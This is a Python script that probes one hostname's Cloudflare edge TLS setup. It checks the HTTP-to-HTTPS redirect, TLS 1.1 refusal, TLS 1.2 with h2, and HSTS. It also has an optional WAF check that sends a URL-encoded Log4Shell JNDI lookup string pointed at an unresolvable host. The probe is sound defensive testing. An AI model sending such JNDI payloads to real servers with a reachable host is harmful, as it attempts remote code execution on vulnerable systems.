"""Read-only external probe of the Cloudflare edge TLS posture (issue 691).

For one hostname it checks, with no credentials and no Cloudflare API call:

* ``http://<host>/x`` answers 301 or 308 with ``Location: https://<host>/x``
  and an empty or tiny body;
* a TLS 1.1 handshake fails (not ok, marked skipped, when the local OpenSSL
  cannot offer TLS 1.1: the check fails closed);
* a TLS 1.2 handshake succeeds and ALPN negotiates ``h2``;
* with ``--waf`` (apex and ``www`` only), one harmless Log4Shell-shaped query
  string (CVE-2021-44228, covered by the Cloudflare Free Managed Ruleset) is
  answered 403 by Cloudflare. The lookup target is ``probe.invalid``, which can
  never resolve, so nothing is executed anywhere.

The presence of ``Strict-Transport-Security`` on the HTTPS response is reported
as information only and never fails the probe. Network calls are injectable.
Exit code 0 only when every non-skipped check passes.
"""

from __future__ import annotations

import argparse
import http.client
import json
import socket
import ssl
import subprocess  # nosec B404 - runs only the fixed openssl s_client argv
import sys
from collections.abc import Callable, Sequence
from typing import Any

# AC1 says "no content": no page is served. Cloudflare's own 301 carries a
# short HTML stub, with the Web Analytics script 534 bytes long, so a body up to
# this size is accepted as "no content".
MAX_BODY_BYTES = 1024
REDIRECT_STATUSES = (301, 308)
TIMEOUT_SECONDS = 10
# ${jndi:ldap://probe.invalid/a}, URL-encoded; ``.invalid`` never resolves.
WAF_PROBE_PATH = "/?q=%24%7Bjndi%3Aldap%3A%2F%2Fprobe.invalid%2Fa%7D"
WAF_BLOCK_STATUS = 403
SKIPPED_NO_TLS11 = "skipped: client cannot offer TLS 1.1"
UNPROVEN_TLS11 = "skipped: TLS 1.1 refusal not proven"
# Only these TLS-level messages prove that the server refused TLS 1.1.
REFUSAL_MARKERS = (
    "alert protocol version",
    "unsupported protocol",
    "wrong version number",
    "alert handshake failure",
)
# Output of ``openssl s_client`` that means the network, not TLS, failed.
NETWORK_MARKERS = (
    "connect:errno",
    "bio_lookup",
    "name or service not known",
    "connection refused",
    "connection timed out",
    "network is unreachable",
)

HttpGet = Callable[[str, str, bool], tuple[int, dict[str, str], bytes]]
Handshake = Callable[[str, str], str | None]
Runner = Callable[..., Any]


def http_get(host: str, path: str, secure: bool) -> tuple[int, dict[str, str], bytes]:
    """Return status, lower-cased headers and a body prefix; no redirect follow."""
    factory = http.client.HTTPSConnection if secure else http.client.HTTPConnection
    connection = factory(host, timeout=TIMEOUT_SECONDS)
    try:
        connection.request("GET", path)
        response = connection.getresponse()
        headers = {key.lower(): value for key, value in response.getheaders()}
        return response.status, headers, response.read(MAX_BODY_BYTES + 1)
    finally:
        connection.close()


def _context() -> ssl.SSLContext:
    """Return a verifying client context pinned to TLS 1.2 that offers h2."""
    context = ssl.create_default_context()
    context.minimum_version = ssl.TLSVersion.TLSv1_2
    context.maximum_version = ssl.TLSVersion.TLSv1_2
    context.set_alpn_protocols(["h2", "http/1.1"])
    return context


def tls12_handshake(host: str) -> str | None:
    """Return the ALPN protocol (or "") of a TLS 1.2 handshake, None on failure.

    A network error (DNS, timeout, reset) is raised as ``OSError``.
    """
    try:
        with socket.create_connection((host, 443), timeout=TIMEOUT_SECONDS) as raw:
            with _context().wrap_socket(raw, server_hostname=host) as tls:
                return tls.selected_alpn_protocol() or ""
    except ssl.SSLError:
        return None


def openssl_tls11_argv(host: str) -> list[str]:
    """Return the fixed ``openssl s_client`` argv offering only TLS 1.1.

    The probe never builds a TLS 1.1 context of its own: the attempt runs in
    the system ``openssl`` binary, sends no request (stdin is empty) and only
    asks whether the server accepts the protocol. The security level is
    lowered so a modern OpenSSL can still offer TLS 1.1.
    """
    return [
        "openssl",
        "s_client",
        "-connect",
        f"{host}:443",
        "-servername",
        host,
        "-tls1_1",
        "-cipher",
        "DEFAULT:@SECLEVEL=0",
        "-brief",
    ]


def classify_tls11(returncode: int, output: str) -> str | None:
    """Map an ``openssl s_client -tls1_1`` result to the handshake contract.

    Returns "" when the server accepted TLS 1.1 and None when it refused.
    Raises ``ValueError`` when this OpenSSL cannot offer TLS 1.1 and
    ``OSError`` on a network error, so neither can pass as a refusal.
    """
    lowered = output.lower()
    if "no protocols available" in lowered:
        raise ValueError(SKIPPED_NO_TLS11)
    if any(marker in lowered for marker in NETWORK_MARKERS):
        raise OSError(f"network error during the TLS 1.1 attempt: {output[:120]}")
    if returncode == 0 and "protocol version: tlsv1.1" in lowered:
        return ""
    if returncode != 0 and any(marker in lowered for marker in REFUSAL_MARKERS):
        return None
    # Unknown option, no ciphers, a reset after connect, a broken binary: TLS
    # 1.1 was never proven refused, so fail closed instead of passing.
    raise ValueError(f"{UNPROVEN_TLS11}: {output.strip()[:120]}")


def tls11_handshake(host: str, runner: Runner = subprocess.run) -> str | None:
    """Try TLS 1.1 through ``openssl s_client``; see ``classify_tls11``."""
    try:
        result = runner(  # fixed argv, no shell, no request is sent
            openssl_tls11_argv(host),
            input="",
            capture_output=True,
            text=True,
            timeout=TIMEOUT_SECONDS,
            check=False,
        )
    except FileNotFoundError as error:
        raise ValueError(SKIPPED_NO_TLS11) from error
    except subprocess.TimeoutExpired as error:
        raise OSError("TLS 1.1 attempt timed out") from error
    return classify_tls11(result.returncode, f"{result.stdout}\n{result.stderr}")


def handshake(host: str, version_name: str) -> str | None:
    """Dispatch the TLS 1.1 or TLS 1.2 handshake of one host."""
    if version_name == "TLSv1_1":
        return tls11_handshake(host)
    return tls12_handshake(host)


def check_redirect(host: str, getter: HttpGet) -> dict[str, Any]:
    """Check the plain-HTTP permanent redirect to the same path over HTTPS."""
    status, headers, body = getter(host, "/x", False)
    expected = f"https://{host}/x"
    ok = (
        status in REDIRECT_STATUSES
        and headers.get("location") == expected
        and len(body) <= MAX_BODY_BYTES
    )
    return {
        "name": "http-redirect",
        "ok": ok,
        "status": status,
        "location": headers.get("location"),
        "bodyBytes": len(body),
    }


def check_tls11_refused(host: str, shaker: Handshake) -> dict[str, Any]:
    """Check that a TLS 1.1 handshake fails.

    Fails closed: when this client cannot offer TLS 1.1 the check is not ok,
    because AC2 was never tested; run the probe from a client that can.
    """
    try:
        result = shaker(host, "TLSv1_1")
    except ValueError as error:
        return {"name": "tls11-refused", "ok": False, "skipped": str(error)}
    return {"name": "tls11-refused", "ok": result is None}


def check_tls12_h2(host: str, shaker: Handshake) -> dict[str, Any]:
    """Check that TLS 1.2 succeeds and ALPN negotiates h2."""
    try:
        alpn = shaker(host, "TLSv1_2")
    except ValueError:
        return {"name": "tls12-h2", "ok": False, "alpn": None}
    return {"name": "tls12-h2", "ok": alpn == "h2", "alpn": alpn}


def hsts_info(host: str, getter: HttpGet) -> dict[str, Any]:
    """Report Strict-Transport-Security on the HTTPS response (info only)."""
    try:
        _, headers, _ = getter(host, "/", True)
    except (OSError, http.client.HTTPException):
        return {"name": "hsts", "ok": True, "info": "unreachable"}
    value = headers.get("strict-transport-security")
    return {"name": "hsts", "ok": True, "info": value is not None, "value": value}


def check_waf_blocks(host: str, getter: HttpGet) -> dict[str, Any]:
    """Check that the managed WAF blocks one known attack probe over HTTPS."""
    status, headers, _ = getter(host, WAF_PROBE_PATH, True)
    by_cloudflare = headers.get("server") == "cloudflare" and "cf-ray" in headers
    return {
        "name": "waf-blocks",
        "ok": status == WAF_BLOCK_STATUS and by_cloudflare,
        "status": status,
        "byCloudflare": by_cloudflare,
    }


def run_probe(
    host: str, getter: HttpGet, shaker: Handshake, waf: bool = False
) -> dict[str, Any]:
    """Run every check for one host and return the JSON-ready result."""
    checks = [
        check_redirect(host, getter),
        check_tls11_refused(host, shaker),
        check_tls12_h2(host, shaker),
        hsts_info(host, getter),
    ]
    if waf:
        checks.append(check_waf_blocks(host, getter))
    return {"host": host, "ok": all(c["ok"] for c in checks), "checks": checks}


def main(
    argv: Sequence[str] | None = None,
    getter: HttpGet = http_get,
    shaker: Handshake = handshake,
) -> int:
    """Probe one hostname, print JSON and return 0 only when it passes."""
    parser = argparse.ArgumentParser(description="Read-only edge TLS probe.")
    parser.add_argument("--host", required=True, help="Hostname to probe.")
    parser.add_argument(
        "--waf",
        action="store_true",
        help="Also send one harmless attack probe (apex and www only).",
    )
    args = parser.parse_args(argv)
    try:
        result = run_probe(args.host, getter, shaker, args.waf)
    except (OSError, http.client.HTTPException) as error:
        result = {"host": args.host, "ok": False, "error": type(error).__name__}
    print(json.dumps(result, indent=2))
    return 0 if result["ok"] else 1


if __name__ == "__main__":  # pragma: no cover
    sys.exit(main())
